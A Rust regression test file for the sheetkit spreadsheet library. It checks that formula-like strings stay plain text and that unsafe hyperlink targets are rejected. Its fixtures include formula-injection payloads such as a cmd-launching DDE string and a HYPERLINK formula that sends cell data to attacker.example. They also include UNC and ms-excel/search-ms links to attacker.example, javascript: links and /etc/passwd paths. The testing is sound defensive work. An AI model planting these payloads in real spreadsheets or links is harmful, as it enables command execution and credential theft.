//! Regression tests for active-content policy on write paths: plain strings
//! are never promoted to formulas, and hyperlinks are validated before they
//! reach the worksheet relationships.

use std::io::Read;

use sheetkit_core::cell::CellValue;
use sheetkit_core::error::Error;
use sheetkit_core::hyperlink::{HyperlinkPolicy, HyperlinkType};
use sheetkit_core::workbook::Workbook;

const FORMULA_LIKE_STRINGS: [&str; 7] = [
    "=1+1",
    "+cmd|' /C calc'!A0",
    "-1+1",
    "@SUM(1)",
    "\t=1+1",
    "=cmd|' /C calc'!A0",
    "=HYPERLINK(\"http://attacker.example/?\"&A1,\"click\")",
];

fn zip_part(buffer: &[u8], name: &str) -> String {
    let mut archive = zip::ZipArchive::new(std::io::Cursor::new(buffer)).unwrap();
    let mut text = String::new();
    archive
        .by_name(name)
        .unwrap()
        .read_to_string(&mut text)
        .unwrap();
    text
}

#[test]
fn formula_like_strings_stay_text_on_every_write_path() {
    let strings: Vec<CellValue> = FORMULA_LIKE_STRINGS
        .iter()
        .map(|value| CellValue::from(*value))
        .collect();
    let mut wb = Workbook::new();
    for (index, value) in FORMULA_LIKE_STRINGS.iter().enumerate() {
        wb.set_cell_value("Sheet1", &format!("A{}", index + 1), *value)
            .unwrap();
    }
    wb.set_cell_values(
        "Sheet1",
        FORMULA_LIKE_STRINGS
            .iter()
            .enumerate()
            .map(|(index, value)| (format!("B{}", index + 1), CellValue::from(*value)))
            .collect(),
    )
    .unwrap();
    wb.set_row_values("Sheet1", 10, 1, strings.clone()).unwrap();
    wb.set_sheet_data("Sheet1", vec![strings], 11, 1).unwrap();

    let buffer = wb.save_to_buffer().unwrap();
    assert!(!zip_part(&buffer, "xl/worksheets/sheet1.xml").contains("<f"));

    let reopened = Workbook::open_from_buffer(&buffer).unwrap();
    for (index, value) in FORMULA_LIKE_STRINGS.iter().enumerate() {
        let column = char::from(b'A' + u8::try_from(index).unwrap());
        let row = u32::try_from(index + 1).unwrap();
        for cell in [
            format!("A{row}"),
            format!("B{row}"),
            format!("{column}10"),
            format!("{column}11"),
        ] {
            assert_eq!(
                reopened.get_cell_value("Sheet1", &cell).unwrap(),
                CellValue::String((*value).to_string()),
                "{cell}"
            );
        }
    }
}

#[test]
fn workbook_hyperlink_rejects_invalid_reference_target_and_text() {
    let mut wb = Workbook::new();
    let https = || HyperlinkType::External("https://example.com".to_string());
    let rejected: [(&str, HyperlinkType, Option<String>, Option<String>); 6] = [
        ("not a cell <x>", https(), None, None),
        ("A1", HyperlinkType::External(String::new()), None, None),
        (
            "A1",
            HyperlinkType::External(format!("https://example.com/{}", "a".repeat(70_000))),
            None,
            None,
        ),
        (
            "A1",
            HyperlinkType::Email("javascript:alert(1)".to_string()),
            None,
            None,
        ),
        (
            "A1",
            HyperlinkType::External("https://a.example/\n\tb c".to_string()),
            None,
            None,
        ),
        (
            "A1:XFD1048576",
            https(),
            Some("d".repeat(100_000)),
            Some("t".repeat(100_000)),
        ),
    ];
    for (cell, link, display, tooltip) in rejected {
        let error = wb
            .set_cell_hyperlink("Sheet1", cell, link, display.as_deref(), tooltip.as_deref())
            .unwrap_err();
        assert!(
            matches!(
                error,
                Error::InvalidCellReference(_) | Error::InvalidArgument(_)
            ),
            "{cell}: {error:?}"
        );
    }

    wb.set_cell_hyperlink("Sheet1", "A1:B2", https(), Some("Example"), Some("Tip"))
        .unwrap();
    let buffer = wb.save_to_buffer().unwrap();
    let rels = zip_part(&buffer, "xl/worksheets/_rels/sheet1.xml.rels");
    assert_eq!(rels.matches("<Relationship ").count(), 1);
    assert!(rels.contains("https://example.com"));
}

#[test]
fn hyperlink_policy_blocks_credential_leaking_targets() {
    let policy = HyperlinkPolicy::web();
    for target in [
        "file:///etc/passwd",
        "\\\\attacker.example\\share\\x.xlsx",
        "file://attacker.example/share/x",
        "javascript:alert(1)",
        "ms-excel:ofe|u|http://attacker.example/x.xlsx",
        "search-ms:query=x&crumb=location:\\\\attacker.example\\s",
        "../../../../etc/passwd",
    ] {
        let link = HyperlinkType::External(target.to_string());
        assert!(
            matches!(policy.check(&link), Err(Error::InvalidArgument(_))),
            "{target}"
        );
    }
    let external_book =
        HyperlinkType::Internal("'\\\\attacker.example\\share\\[b.xlsx]S'!A1".to_string());
    assert!(policy.check(&external_book).is_err());
    assert!(policy
        .check(&HyperlinkType::External("https://example.com".to_string()))
        .is_ok());
}
